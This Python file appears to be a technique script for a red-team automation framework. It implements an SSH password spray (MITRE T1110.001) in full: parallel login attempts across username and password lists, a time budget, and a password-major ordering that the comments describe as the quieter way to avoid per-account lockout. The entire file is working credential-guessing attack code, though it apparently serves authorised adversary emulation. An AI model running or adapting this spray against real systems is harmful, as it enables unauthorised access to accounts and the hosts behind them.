# Author: Suhail Akhtar — Enhancement: ARTEX Red execution layer (technique script).
"""T1110.001 Password Guessing (bounded, parallel, time-boxed SSH password spray).

Enhancement (Author: Suhail Akhtar): the previous version tried up to 50
candidates strictly serially at 15 s each (worst case 750 s) against a catalog
timeout of 180 s. When the executor killed the run at the timeout the script had
not yet reached its single np.emit() call, so the action ended "failed" with no
evidence and no record of a password that may already have matched. This version:
  * runs attempts in a bounded thread pool (parallel, modest width to limit
    lockout risk), stops at the first match;
  * honours an internal wall-clock budget below the catalog timeout, so it always
    emits structured evidence (every attempt made + any match) instead of being
    killed mid-run;
  * supports a usernames list (spray several accounts), and an optional
    stop_after_failures lockout guard.
Nothing here can run an arbitrary command: the probe is always the harmless `id`.
"""
import os
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import netprobe as np

target = os.environ.get("RED_TARGET", "").strip()
p = np.params()

usernames = np.split_list(p.get("usernames"))
single_user = (p.get("username") or "").strip()
if not usernames and single_user:
    usernames = [single_user]
usernames = usernames[:20]

candidates = np.split_list(p.get("passwords"))
single_pw = p.get("password") or ""
if not candidates and single_pw:
    candidates = [single_pw]
candidates = candidates[:50]

port = np.parse_int(p.get("port"), 22, 1, 65535)
workers = np.parse_int(p.get("workers"), 8, 1, 16)
per_attempt = np.parse_int(p.get("per_attempt_ms"), 12000, 2000, 30000) / 1000.0
# Internal budget stays safely under the 240 s catalog timeout so the script
# always reaches np.emit() rather than being killed by the executor.
budget = np.parse_int(p.get("budget_ms"), 180000, 5000, 220000) / 1000.0
# Optional lockout guard: abort the whole spray after this many failed attempts
# (0 disables it; the hard cap of usernames*candidates still applies).
stop_after_failures = np.parse_int(p.get("stop_after_failures"), 0, 0, 1000)

if not usernames or not candidates:
    np.emit({"target": target, "ok": False, "error": "username(s) and passwords are required"}, code=2)

# Build the (username, password) work list. Order password-major so a spray
# tries one password across all accounts before moving to the next — the quieter
# ordering that is least likely to trip per-account lockout.
work = [(u, c) for c in candidates for u in usernames]

deadline = time.monotonic() + budget
lock = threading.Lock()
attempts = []
matches = {}            # username -> matched password index within candidates
stop = threading.Event()
tool_missing = {"flag": False, "error": ""}
failures = {"n": 0}


def attempt(job):
    idx, (username, candidate) = job
    if stop.is_set() or time.monotonic() >= deadline:
        return
    if not np.valid_username(username):
        with lock:
            attempts.append({"index": idx, "username": username, "ok": False, "error": "invalid username"})
        return
    res = np.ssh_exec(target, port, username, candidate, "id", timeout=per_attempt)
    if res.get("tool_missing"):
        with lock:
            tool_missing["flag"] = True
            tool_missing["error"] = res.get("error", "ssh tool missing")
        stop.set()
        return
    ok = bool(res.get("ok"))
    with lock:
        attempts.append({"index": idx, "username": username, "ok": ok, "exit_code": res.get("exit_code")})
        if ok:
            # Record the candidate index of the matched password for chaining.
            if username not in matches:
                matches[username] = candidates.index(candidate)
            stop.set()
        else:
            failures["n"] += 1
            if stop_after_failures and failures["n"] >= stop_after_failures:
                stop.set()


jobs = list(enumerate(work))
with ThreadPoolExecutor(max_workers=max(1, min(workers, len(jobs)))) as pool:
    futures = [pool.submit(attempt, job) for job in jobs]
    for f in futures:
        # Each attempt is itself time-bounded by per_attempt; this join lets the
        # pool wind down once stop is set or the deadline passes.
        f.result()
        if stop.is_set() and tool_missing["flag"]:
            break

if tool_missing["flag"]:
    np.emit({"target": target, "ok": False, "error": tool_missing["error"]}, code=1)

timed_out = time.monotonic() >= deadline and not matches and not stop_after_failures
attempts.sort(key=lambda a: a["index"])
matched_users = sorted(matches.keys())
print("T1110.001 target=%s users=%d candidates=%d attempts=%d matched=%d%s" % (
    target, len(usernames), len(candidates), len(attempts), len(matched_users),
    " (budget reached)" if timed_out else ""))
np.emit({
    "target": target,
    "usernames": usernames,
    "candidates_tried": len(candidates),
    "attempts": attempts,
    "attempts_made": len(attempts),
    "authenticated": len(matched_users) > 0,
    "matched_users": matched_users,
    "matches": matches,
    "budget_reached": timed_out,
    "workers": workers,
})
